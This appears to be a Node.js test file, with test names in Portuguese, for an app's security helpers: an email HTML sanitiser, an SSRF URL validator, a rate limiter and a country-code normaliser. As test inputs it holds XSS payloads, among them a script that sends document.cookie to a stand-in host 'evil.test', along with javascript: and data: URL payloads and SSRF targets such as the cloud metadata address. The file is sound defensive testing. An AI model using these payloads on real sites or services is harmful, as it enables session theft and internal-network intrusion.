import test from 'node:test';
import assert from 'node:assert/strict';
import { sanitizeEmailHtml } from '../src/lib/sanitizeHtml';
import { validatePublicWebsiteUrl } from '../src/lib/domainTools/validators';
import { rateLimit } from '../src/lib/rateLimiter';
import { normalizeCountryCode } from '../src/lib/geoDetect';

test('1. sanitizeEmailHtml remove scripts, iframes, svgs e event handlers inline', () => {
  const dirty = `
    <div>
      <p onclick="alert(1)">Olá</p>
      <script>fetch('https://evil.test?c=' + document.cookie)</script>
      <img src="https://www.wehosthere.com/logo.png" onerror="alert(2)" />
      <svg onload="alert(3)"><circle /></svg>
      <iframe src="https://evil.test"></iframe>
    </div>
  `;
  const clean = sanitizeEmailHtml(dirty);
  assert.equal(/<script/i.test(clean), false);
  assert.equal(/<iframe/i.test(clean), false);
  assert.equal(/<svg/i.test(clean), false);
  assert.equal(/\bonclick\s*=/i.test(clean), false);
  assert.equal(/\bonerror\s*=/i.test(clean), false);
  assert.equal(/\bonload\s*=/i.test(clean), false);
  assert.equal(clean.includes('Olá'), true);
  assert.equal(clean.includes('https://www.wehosthere.com/logo.png'), true);
});

test('2. sanitizeEmailHtml neutraliza esquemas javascript:, vbscript: e data:text/html', () => {
  const dirty = `
    <a href="javascript:alert(1)">Link 1</a>
    <a href="  JaVaScRiPt:alert(2)">Link 2</a>
    <a href="vbscript:msgbox(1)">Link 3</a>
    <img src="data:text/html,<script>alert(1)</script>" />
    <img src="data:image/png;base64,iVBORw0KGgo=" />
  `;
  const clean = sanitizeEmailHtml(dirty);
  assert.equal(/javascript:/i.test(clean), false);
  assert.equal(/vbscript:/i.test(clean), false);
  assert.equal(/data:text\/html/i.test(clean), false);
  assert.equal(clean.includes('data:image/png;base64,iVBORw0KGgo='), true);
});

test('3. validatePublicWebsiteUrl bloqueia alvos internos, loopback e metadata cloud (SSRF)', async () => {
  await assert.rejects(() => validatePublicWebsiteUrl('http://127.0.0.1:8080/admin'));
  await assert.rejects(() => validatePublicWebsiteUrl('http://169.254.169.254/latest/meta-data/'));
  await assert.rejects(() => validatePublicWebsiteUrl('http://192.168.1.1/'));
});

test('4. rateLimit bloqueia excesso de tentativas dentro da janela configurada', () => {
  const key = `audit_test_${Date.now()}`;
  const r1 = rateLimit(key, 2, 60_000);
  const r2 = rateLimit(key, 2, 60_000);
  const r3 = rateLimit(key, 2, 60_000);
  assert.equal(r1.success, true);
  assert.equal(r2.success, true);
  assert.equal(r3.success, false);
});

test('5. normalizeCountryCode normaliza códigos e nomes legados sem aceitar entradas arbitrárias', () => {
  assert.equal(normalizeCountryCode('us'), 'US');
  assert.equal(normalizeCountryCode('Mozambique'), 'MZ');
  assert.equal(normalizeCountryCode('T1'), 'XX');
  assert.equal(normalizeCountryCode('<script>'), 'XX');
});
